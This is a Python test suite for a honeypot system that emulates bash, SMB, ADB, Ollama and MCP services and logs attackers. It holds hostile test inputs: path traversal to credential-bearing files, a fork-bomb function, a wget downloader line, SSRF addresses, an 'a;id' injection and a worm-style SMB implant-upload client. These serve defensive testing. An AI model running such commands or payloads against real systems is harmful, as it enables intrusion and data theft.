# =============================================================================
# Jebakan - Python-Based Honeypot System
# =============================================================================
#
# Author: Keith Pachulski
# Company: Red Cell Security, LLC
# Email: keith@redcellsecurity.org
# Website: www.redcellsecurity.org
#
# Copyright (c) 2025 Keith Pachulski. All rights reserved.
#
# License: This software is licensed under the MIT License.
#          You are free to use, modify, and distribute this software
#          in accordance with the terms of the license.
#
# Purpose: This module is part of the Jebakan honeypot system, designed to
#          create convincing decoy systems to attract and detect attackers.
#          It provides service emulation, attack logging, and threat intelligence
#          gathering capabilities for cybersecurity research and network protection.
#
# DISCLAIMER: This software is provided "as-is," without warranty of any kind,
#             express or implied, including but not limited to the warranties
#             of merchantability, fitness for a particular purpose, and non-infringement.
#             In no event shall the authors or copyright holders be liable for any claim,
#             damages, or other liability, whether in an action of contract, tort, or otherwise,
#             arising from, out of, or in connection with the software or the use or other dealings
#             in the software.
#
# =============================================================================
#!/usr/bin/env python3
"""
Standalone tests. Run with the virtual environment's Python:

    ~/.cache/va-pt/venvs/jebakan/bin/python -m unittest discover -s tests -v
"""

import copy
import hashlib
import hmac
import json
import os
import random
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unittest

import requests

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path[:0] = [ROOT, os.path.join(ROOT, "tests")]

from core import central, vfs                                          # noqa: E402
from core.config import DEFAULT_CONFIG, Config, bind_address, random_hostname, validate  # noqa: E402
from core.events import EventHub                                       # noqa: E402
from core.fetch import Refused, next_stage, public_ip                  # noqa: E402
from core.manager import Manager                                       # noqa: E402
from core.shell import Shell                                           # noqa: E402
from core.web import Access, Console                                  # noqa: E402
from services import ntlm                                             # noqa: E402
from services.base_service import BaseService                         # noqa: E402
from mock_central import MockCentral                                   # noqa: E402


class Sess:
    """Stands in for a connection."""
    ip, port, service, id = "198.51.100.9", 4444, "ssh", "0" * 16

    def __init__(self):
        self.seen = []

        class hub:
            class fetcher:
                submit = staticmethod(lambda *a, **k: None)
        self.hub = hub

    def log(self, event, **k):
        self.seen.append((event, k))

    def command(self, *a, **k):
        pass

    def output(self, text):
        pass


def shell():
    c = copy.deepcopy(DEFAULT_CONFIG)
    c["deception"]["seed"] = "test"
    b = vfs.Bait("test")
    return Shell(Sess(), vfs.build(c, b), c, "root", "high", cwd="/tmp", bait=b)


def until(check, seconds=20):
    end = time.time() + seconds
    while time.time() < end:
        if check():
            return True
        time.sleep(0.1)
    return False


class ShellMatchesBash(unittest.TestCase):
    SCRIPTS = [
        "for i in 1 2 3; do echo n$i; done",
        "for i in $(seq 1 3); do if [ $i -eq 2 ]; then echo two; elif [ $i = 3 ]; then echo three; else echo other; fi; done",
        "i=0; while [ $i -lt 4 ]; do i=$((i+1)); [ $i -eq 2 ] && continue; [ $i -eq 4 ] && break; echo $i; done",
        'x=arm7; case "$x" in x86*) echo intel;; arm*|mips) echo arm;; *) echo no;; esac',
        'f() { echo "in $1 $#"; return 3; }; f a b; echo $?',
        'echo a b c | while read x y; do echo "$y-$x"; done',
        "{ echo a; echo b; } | sort -r | head -1",
        'g() { for q in "$@"; do echo q$q; done; }; g 1 2 3',
        "false && echo 5 | cat; echo 6; echo pre; exit 4; echo post",
        "A=1; sh -c 'A=2; echo $A; exit'; echo $A",
        "if [ 1 = 1 ]; then\n  echo multi\n  if [ 2 = 3 ]; then echo no; else echo nested; fi\nfi",
        'V=x; cat <<EOF\n$V 1\nEOF\ncat <<"EOF"\n$V 2\nEOF',
        "echo \"a;b\" ';' \"c|d\" \"(e)\" # comment ; echo hidden",
    ]

    def test_same_output(self):
        for s in self.SCRIPTS:
            with self.subTest(s):
                real = subprocess.run(["bash", "-c", s], capture_output=True, text=True, cwd="/tmp").stdout
                self.assertEqual(shell().batch(s), real)

    def test_unfinished_lines_continue(self):
        sh = shell()
        self.assertEqual([sh.run(x) for x in ("for i in 1 2", "do echo $i", "done")], ["", "", "1\n2\n"])

    def test_hostile_input_ends(self):
        start = time.time()
        for s in ("while true; do echo x; done", "f() { f; f; }; f", "(" * 500, "if " * 3000, "$(" * 2000, "x=a; for i in $(seq 60); do x=$x$x; done"):
            shell().batch(s)
        self.assertLess(time.time() - start, 20)

    def test_never_reads_the_host(self):
        self.assertIn("web-prod-01", shell().batch("cat ../../../../etc/hostname"))
        self.assertIn("No such file", shell().batch("cat /proc/self/environ"))


class Fetcher(unittest.TestCase):
    def test_private_addresses_refused(self):
        for h in ("127.0.0.1", "10.0.0.1", "169.254.169.254", "0.0.0.0", "100.64.0.1", "2130706433", "224.0.0.1"):
            with self.subTest(h), self.assertRaises(Refused):
                public_ip(h)

    def test_next_stage(self):
        self.assertEqual(next_stage(b"H=http://1.2.3.4\nwget $H/a.sh; # http://docs/x\n"), ["http://1.2.3.4/a.sh"])


class Settings(unittest.TestCase):
    def test_interface_name(self):
        self.assertEqual(bind_address("lo"), "127.0.0.1")
        self.assertEqual(bind_address("192.0.2.4"), "192.0.2.4")
        with self.assertRaises(ValueError):
            bind_address("nope0")


class HoneypotName(unittest.TestCase):
    OLD = ("web-prod-01", "SQL-PROD-01", "WIN-SRV2019", "data-prod-02")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()

    def tearDown(self):
        self.tmp.cleanup()

    def load(self, sub="a"):
        return Config(os.path.join(self.tmp.name, sub, "honeypot.json"), self.tmp.name)

    @staticmethod
    def name(cfg):
        return cfg.data["deception"]["system_info"]["hostname"]

    def test_random_once_per_install(self):
        cfg = self.load()
        self.assertEqual(self.name(self.load()), self.name(cfg))
        self.assertGreater(len({self.name(self.load(f"i{i}")) for i in range(30)}), 20)
        with open(cfg.path) as f:
            text = f.read()
        for old in self.OLD:
            self.assertNotIn(old, text)

    def test_generated_names_are_valid(self):
        for style in ("linux", "windows", "data", "iot"):
            for _ in range(300):
                n = random_hostname(style)
                self.assertEqual(validate("host", n, "x"), n)
                self.assertLessEqual(len(n), 15 if style == "windows" else 63)

    def test_operator_name(self):
        cfg = self.load()
        cfg.update_section("deception", {"system_info.hostname": "fin-app-02"})
        self.assertEqual((self.name(cfg), cfg.data["services"]["vnc"]["desktop_name"]), ("fin-app-02", "fin-app-02:0 (root)"))
        for bad in ("a b", "-x", "x-", "a" * 64, "a.b", "a;id"):
            with self.subTest(bad), self.assertRaises(ValueError):
                cfg.update_section("deception", {"system_info.hostname": bad})
        cfg.apply_profile("windows")                       # kept, and used for the Windows services
        self.assertEqual((self.name(cfg), cfg.data["services"]["rdp"]["server_name"]), ("fin-app-02",) * 2)
        self.assertEqual(self.name(self.load()), "fin-app-02")
        cfg.update_section("deception", {"system_info.hostname": ""})
        self.assertNotIn(self.name(cfg), ("", "fin-app-02"))
        self.assertEqual(self.name(cfg), cfg.data["services"]["rdp"]["server_name"])

    def test_profile_picks_a_name(self):
        cfg = self.load()
        for p in ("windows", "iot", "data-tier", "linux-web"):
            was = self.name(cfg)
            cfg.apply_profile(p)
            self.assertNotEqual(self.name(cfg), was)
            self.assertNotIn(was, str(cfg.data))

    def test_older_config(self):
        for saved, kept in (("web-prod-01", False), ("my-server", True)):
            path = self.load(saved).path
            with open(path, "w") as f:
                json.dump({"deception": {"system_info": {"hostname": saved}}}, f)
            self.assertEqual(self.name(self.load(saved)) == saved, kept)


class NewServices(unittest.TestCase):
    """SMB, ADB, Ollama and MCP over real sockets, with small hand-written clients."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        d = cls.tmp.name
        cls.cfg = Config(os.path.join(d, "config", "honeypot.json"), d)
        cls.cfg.data["network"]["bind_ip"] = "127.0.0.1"
        cls.cfg.data["fetch"]["enabled"] = False
        cls.hub = EventHub(cls.cfg)
        cls.mgr = Manager(cls.cfg, cls.hub)
        cls.port = {}
        for n in ("smb", "adb", "ollama", "mcp"):
            with socket.socket() as s:
                s.bind(("127.0.0.1", 0))
                cls.port[n] = cls.cfg.data["services"][n]["port"] = s.getsockname()[1]
            assert cls.mgr.start(n), cls.mgr.errors

    @classmethod
    def tearDownClass(cls):
        cls.mgr.stop_all()
        cls.hub.close()
        cls.tmp.cleanup()

    def connect(self, name):
        s = socket.create_connection(("127.0.0.1", self.port[name]), 10)
        self.addCleanup(s.close)
        return s

    def captured(self, data):
        return until(lambda: os.path.exists(os.path.join(self.hub.capture_dir, hashlib.sha256(data).hexdigest())), 5)

    def test_off_by_default(self):
        fresh = Config(os.path.join(self.tmp.name, "x", "honeypot.json"), self.tmp.name).data["services"]
        self.assertFalse(any(fresh[n]["enabled"] for n in self.port))

    def smb1(self, s, cmd, words=b"", data=b"", uid=0, tid=0, mid=64):
        p = b"\xffSMB" + struct.pack("<BIBHH8sHHHHH", cmd, 0, 0x18, 0xc001, 0, bytes(8), 0, tid, 1, uid, mid) + bytes([len(words) // 2]) + words + struct.pack("<H", len(data)) + data
        s.sendall(struct.pack(">I", len(p)) + p)
        r = BaseService.recvn(s, struct.unpack(">I", BaseService.recvn(s, 4))[0])
        f = struct.unpack_from("<BIBHH8sHHHHH", r, 4)
        return {"status": f[1], "sig": f[5], "tid": f[7], "uid": f[9], "mid": f[10]}

    def test_smb_worm(self):
        s = self.connect("smb")
        self.smb1(s, 0x72, data=b"\x02NT LM 0.12\0")
        uid = self.smb1(s, 0x73, struct.pack("<BBHHHHIHHII", 255, 0, 0, 4356, 10, 0, 0, 1, 0, 0, 0xd4), bytes(9))["uid"]
        tid = self.smb1(s, 0x75, struct.pack("<BBHHH", 255, 0, 0, 0, 1), b"\0" + "\\\\h\\IPC$\0".encode("utf-16-le") + b"?????\0", uid)["tid"]

        def transact(cmd, setup, timeout=0, par=b"", dat=b""):
            at = 63 + 2 * len(setup)
            words = struct.pack("<HHHHBBHIHHHHHBB", len(par), len(dat), 1, 0, 0, 0, 0, timeout, 0, len(par), at, len(dat), at + len(par), len(setup), 0)
            return self.smb1(s, cmd, words + struct.pack(f"<{len(setup)}H", *setup), par + dat, uid, tid, 65)
        self.assertEqual(transact(0x25, [0x23, 0])["status"], 0xc0000205)
        ping = transact(0x32, [0x0e], 0x23)
        self.assertEqual(ping["mid"], 81)
        k = struct.unpack("<I", ping["sig"][:4])[0]
        key = struct.pack("<I", (2 * k ^ (((k >> 16 | k & 0xff0000) >> 8) | ((k << 16 | k & 0xff00) << 8))) & 0xffffffff)
        xor = lambda b: bytes(c ^ key[i % 4] for i, c in enumerate(b))
        payload = os.urandom(6000)
        for i in range(0, 6000, 4096):
            part = payload[i:i + 4096]
            transact(0x32, [0x0e], 0xc8, xor(struct.pack("<III", 6000, len(part), i)), xor(part))
        self.assertTrue(self.captured(payload))

    def test_ntlm(self):
        self.assertEqual(ntlm.md4(b"abc").hex(), "a448017aaf21d8525fc10ae87aa6729d")
        ch, blob, u = bytes(range(8)), os.urandom(40), "User".encode("utf-16-le")
        k = hmac.new(ntlm.md4("pw".encode("utf-16-le")), "USERDOM".encode("utf-16-le"), "md5").digest()
        a = ntlm.Answer("User", "DOM", "", b"", hmac.new(k, ch + blob, "md5").digest() + blob, ch)
        self.assertTrue(a.session_key("pw"))
        self.assertIsNone(a.session_key("other"))

    def test_adb(self):
        s = self.connect("adb")
        num = lambda b: struct.unpack("<I", b)[0]
        send = lambda c, a, b, d=b"": s.sendall(struct.pack("<6I", num(c), a, b, len(d), sum(d), num(c) ^ 0xffffffff) + d)

        def get():
            h = struct.unpack("<6I", BaseService.recvn(s, 24))
            return struct.pack("<I", h[0]), h[1], BaseService.recvn(s, h[3])
        send(b"CNXN", 0x01000000, 4096, b"host::\0")
        self.assertIn(b"device::", get()[2])
        send(b"OPEN", 1, 0, b"shell:id; echo done\0")
        self.assertEqual(get()[0], b"OKAY")
        out = get()[2]
        self.assertIn(b"uid=2000(shell)", out)
        self.assertIn(b"done", out)
        send(b"OKAY", 1, 1)
        self.assertEqual(get()[0], b"CLSE")
        send(b"OPEN", 3, 0, b"exec:cd /data/local/tmp; echo x > .a; cat .a; echo y > /system/b\0")
        while not (r := get())[2]:
            pass
        self.assertTrue(r[2].startswith(b"x\n") and b"Permission denied" in r[2], r[2])
        send(b"OPEN", 2, 0, b"sync:\0")
        while (r := get())[0] != b"OKAY":
            pass
        apk = b"PK" + os.urandom(500)
        path = b"/data/local/tmp/a.apk,33188"
        send(b"WRTE", 2, r[1], b"SEND" + struct.pack("<I", len(path)) + path + b"DATA" + struct.pack("<I", len(apk)) + apk + b"DONE" + struct.pack("<I", 1))
        self.assertTrue(self.captured(apk))

    def test_ollama(self):
        u = f"http://127.0.0.1:{self.port['ollama']}"
        self.assertEqual(requests.get(u).text, "Ollama is running")
        m = requests.get(u + "/api/tags").json()["models"][0]["name"]
        ask = lambda t: requests.post(u + "/api/generate", json={"model": m, "prompt": t, "stream": False}).json()["response"]
        self.assertEqual([ask("What is 12*12?"), ask("Reply with only the word READY")], ["144", "READY"])
        self.assertTrue(json.loads(requests.post(u + "/api/chat", json={"model": m, "messages": [{"role": "user", "content": "hi"}]}).text.splitlines()[-1])["done"])

    def test_mcp(self):
        u = f"http://127.0.0.1:{self.port['mcp']}/mcp"
        call = lambda method, **p: requests.post(u, json={"jsonrpc": "2.0", "id": 1, "method": method, "params": p}).json()["result"]
        self.assertIn("protocolVersion", call("initialize", protocolVersion="2025-06-18"))
        self.assertIn("run_command", [t["name"] for t in call("tools/list")["tools"]])
        self.assertEqual(call("tools/call", name="run_command", arguments={"command": "echo $((6*7))"})["content"][0]["text"], "42\n")

    def test_garbage_does_not_break_a_service(self):
        r = random.Random(7)
        smb2 = lambda cmd, body: b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ", 64, 0, 0, cmd, 1, 0, 0, 1, 0, 1, 1) + bytes(16) + body
        for n in self.port:
            for i in range(150):
                junk = r.randbytes(r.randrange(1, 300))
                if n == "smb":
                    junk = (smb2(r.randrange(20), junk) if i % 3 else b"\xffSMB" + bytes([r.choice((0x72, 0x73, 0x75, 0x25, 0x32))]) + junk) if i % 5 else junk
                    junk = struct.pack(">I", len(junk)) + junk
                elif n == "adb" and i % 5:
                    c = struct.unpack("<I", r.choice((b"CNXN", b"OPEN", b"WRTE", b"OKAY", b"CLSE")))[0]
                    junk = struct.pack("<6I", c, r.randrange(4), r.randrange(4), len(junk), 0, c ^ 0xffffffff) + junk
                elif i % 5:
                    junk = b"POST /" + r.choice((b"mcp", b"api/chat", b"api/pull", b"v1/responses", b"messages")) + b" HTTP/1.1\r\nContent-Length: %d\r\n\r\n" % len(junk) + junk
                with socket.create_connection(("127.0.0.1", self.port[n]), 5) as s:
                    s.sendall(junk)
        self.hub.q.join()
        time.sleep(1)
        with self.hub.db() as db:
            self.assertEqual([tuple(x) for x in db.execute("SELECT service,data FROM events WHERE command='error'")], [])
        self.assertEqual(sorted(self.mgr.active), sorted(self.port))


class ConsoleAccess(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        d = self.tmp.name
        cfg = Config(os.path.join(d, "config", "honeypot.json"), d)
        cfg.data["web"]["port"] = 0
        self.token = Access(cfg).new_token()
        self.cfg = cfg
        self.hub = EventHub(cfg)
        self.console = Console(cfg, self.hub, None, "test", None)
        threading.Thread(target=self.console.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.console.socket.getsockname()[1]}/api/"

    def tearDown(self):
        self.console.shutdown()
        self.console.server_close()
        self.hub.close()
        self.tmp.cleanup()

    def sign_in(self, token):
        s = requests.Session()
        s.headers["X-Jebakan"] = "1"
        return s, s.post(self.url + "login", json={"secret": token}).status_code

    def test_token(self):
        self.assertEqual(requests.get(self.url + "config").status_code, 401)
        for bad in ("", "x", self.token[:-1], self.token + "x"):
            self.assertEqual(self.sign_in(bad)[1], 401)
        a, status = self.sign_in(self.token)
        self.assertEqual((status, a.get(self.url + "config").status_code), (200, 200))
        with open(os.path.join(self.tmp.name, "config", "console.access")) as f:
            self.assertNotIn(self.token, f.read())

        # replaced in the console: that browser stays, the others go
        b, _ = self.sign_in(self.token)
        new = a.post(self.url + "access/token", json={}).json()["token"]
        self.assertEqual((a.get(self.url + "config").status_code, b.get(self.url + "config").status_code), (200, 401))
        self.assertEqual((self.sign_in(self.token)[1], self.sign_in(new)[1]), (401, 200))

        # replaced on the command line: everyone goes, without a restart
        Access(self.cfg).new_token()
        self.assertEqual(a.get(self.url + "config").status_code, 401)

    def test_password_replaces_token(self):
        method = lambda: {"method": requests.get(self.url + "login").json()["method"]}
        a, _ = self.sign_in(self.token)
        change = lambda kind, **b: a.post(self.url + "access/" + kind, json=b)
        self.assertEqual(method(), {"method": "token"})
        self.assertEqual(change("password", new="short").status_code, 400)
        self.assertEqual(change("password", new="a long password").status_code, 200)
        self.assertEqual(change("password", secret="wrong", new="another password").status_code, 403)
        self.assertEqual(change("token").status_code, 403)
        self.assertEqual(method(), {"method": "password"})
        self.assertEqual((self.sign_in(self.token)[1], self.sign_in("a long password")[1]), (401, 200))
        tok = Access(self.cfg).new_token()                 # forgotten password: back to a token from the command line
        self.assertEqual((self.sign_in("a long password")[1], self.sign_in(tok)[1]), (401, 200))

    def test_guessing_is_slowed(self):
        self.assertEqual([self.sign_in("x")[1] for _ in range(6)], [401] * 5 + [429])


class CentralServer(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.server = MockCentral(interval=5)
        self.pots = []

    def tearDown(self):
        for hub, mgr, cen in self.pots:
            cen.close()
            mgr.stop_all()
            hub.close()
        self.server.http.shutdown()
        self.tmp.cleanup()

    def honeypot(self, name="a"):
        base = os.path.join(self.tmp.name, name)
        cfg = Config(os.path.join(base, "config", "honeypot.json"), base)
        cfg.data["network"]["bind_ip"] = "127.0.0.1"
        for i, s in enumerate(cfg.data["services"].values()):
            s["enabled"], s["port"] = False, 21000 + os.getpid() % 2000 * 20 + len(self.pots) * 15 + i
        hub = EventHub(cfg)
        mgr = Manager(cfg, hub)
        cen = central.Central(cfg, hub, mgr, "abc1234", os.path.join(base, "data", "central"))
        self.pots.append((hub, mgr, cen))
        return cfg, hub, mgr, cen

    def test_life_of_a_connection(self):
        cfg, hub, mgr, cen = self.honeypot()
        srv = self.server
        hub.log_attack("ssh", "192.0.2.7", 1, "before enrollment", kind="command")
        hub.q.join()
        cen.enroll(srv.token())
        pid = cen.id["honeypot_id"]
        pot = srv.pots[pid]
        self.assertEqual(os.stat(cen.ids.pem).st_mode & 0o777, 0o600)
        self.assertTrue(until(lambda: pot["beats"]))
        self.assertEqual(pot["beats"][0]["version"], "abc1234")

        # events arrive once, in order, without anything from before enrollment
        for i in range(1200):
            hub.log_attack("ssh", "192.0.2.7", 1, f"cmd {i}", {"n": i}, kind="command")
        self.assertTrue(until(lambda: len(pot["events"]) >= 1200))
        names = [e["event"] for e in pot["events"].values() if e["service"] == "ssh"]
        self.assertEqual(names, [f"cmd {i}" for i in range(1200)])

        # an outage delays events, it does not lose them
        srv.down = True
        hub.log_attack("ssh", "192.0.2.7", 1, "during outage", kind="command")
        time.sleep(2)
        srv.down = False
        self.assertTrue(until(lambda: any(e["event"] == "during outage" for e in pot["events"].values()), 40))

        # configuration: applied whole, or refused whole
        port = cfg.data["services"]["redis"]["port"]
        srv.configs[1] = {"version": 1, "services": {"redis": {"enabled": True}}, "sections": {"deception": {"system_info.hostname": "fleet-01"}}}
        pot["want"] = 1
        self.assertTrue(until(lambda: "redis" in mgr.active and cen.managed()))
        self.assertEqual(cfg.data["deception"]["system_info"]["hostname"], "fleet-01")
        srv.configs[2] = {"version": 2, "services": {"redis": {"port": port + 1}, "ssh": {"banner": "bad"}}}
        pot["want"] = 2
        self.assertTrue(until(lambda: pot["beats"][-1]["config"]["state"] == "rejected"))
        self.assertEqual(cfg.data["services"]["redis"]["port"], port)
        srv.configs[3] = {"version": 3, "sections": {"web": {"password_hash": "x"}}}
        pot["want"] = 3
        self.assertTrue(until(lambda: "web" in pot["beats"][-1]["config"]["error"]))

        # commands: only the listed ones, once, and not after they expire
        sha = hub.capture(type("S", (Sess,), {"hub": hub})(), b"payload", "x", "test")
        ids = {n: srv.command(pid, n, a) for n, a in (("upload_capture", {"sha256": sha}), ("stop_service", {"service": "redis"}), ("run_shell", {"cmd": "id"}))}
        bad = srv.command(pid, "upload_capture", {"sha256": "../../config/honeypot.json"})
        old = srv.command(pid, "start_service", {"service": "redis"}, expires_in=-5)
        self.assertTrue(until(lambda: len(pot["results"]) == 5))
        self.assertEqual({k: pot["results"][v]["status"] for k, v in ids.items()}, {"upload_capture": "done", "stop_service": "done", "run_shell": "failed"})
        self.assertEqual((pot["results"][bad]["status"], pot["results"][old]["status"]), ("failed", "expired"))
        self.assertEqual(srv.uploads, {sha: b"payload"})
        self.assertNotIn("redis", mgr.active)

        # certificate renewal, then revocation
        before = open(cen.ids.pem).read()
        pot["renew"] = "2020-01-01T00:00:00Z"
        self.assertTrue(until(lambda: pot["renewed"] == 1 and open(cen.ids.pem).read() != before))
        n = len(pot["beats"])
        self.assertTrue(until(lambda: len(pot["beats"]) > n))
        pot["revoked"] = True
        self.assertTrue(until(lambda: cen.status()["revoked"]))
        cen.unenroll()
        self.assertFalse(cen.status()["enrolled"] or cen.managed() or os.path.exists(cen.ids.pem))

    def test_enrollment_refusals(self):
        srv = self.server
        good = srv.token()
        *_, a = self.honeypot("a")
        a.enroll(good)
        *_, b = self.honeypot("b")
        for token, why in ((good, "already used"), (srv.token(ttl=-1), "expired"), (srv.token(ca="0" * 64), "intercepted"), ("nonsense", "not a Jebakan"), ("jebakan1.e30", "damaged")):
            with self.subTest(why), self.assertRaisesRegex(central.CentralError, why):
                b.enroll(token)
            self.assertFalse(b.status()["enrolled"])
        b.enroll(srv.token())
        *_, c = self.honeypot("c")
        with self.assertRaisesRegex(central.CentralError, "allows 2 honeypots"):
            c.enroll(srv.token())

    def test_server_can_disconnect_a_honeypot(self):
        *_, a = self.honeypot()
        a.enroll(self.server.token())
        cid = self.server.command(a.id["honeypot_id"], "unenroll")
        pot = next(iter(self.server.pots.values()))
        self.assertTrue(until(lambda: cid in pot["results"] and not a.status()["enrolled"]))


if __name__ == "__main__":
    unittest.main()
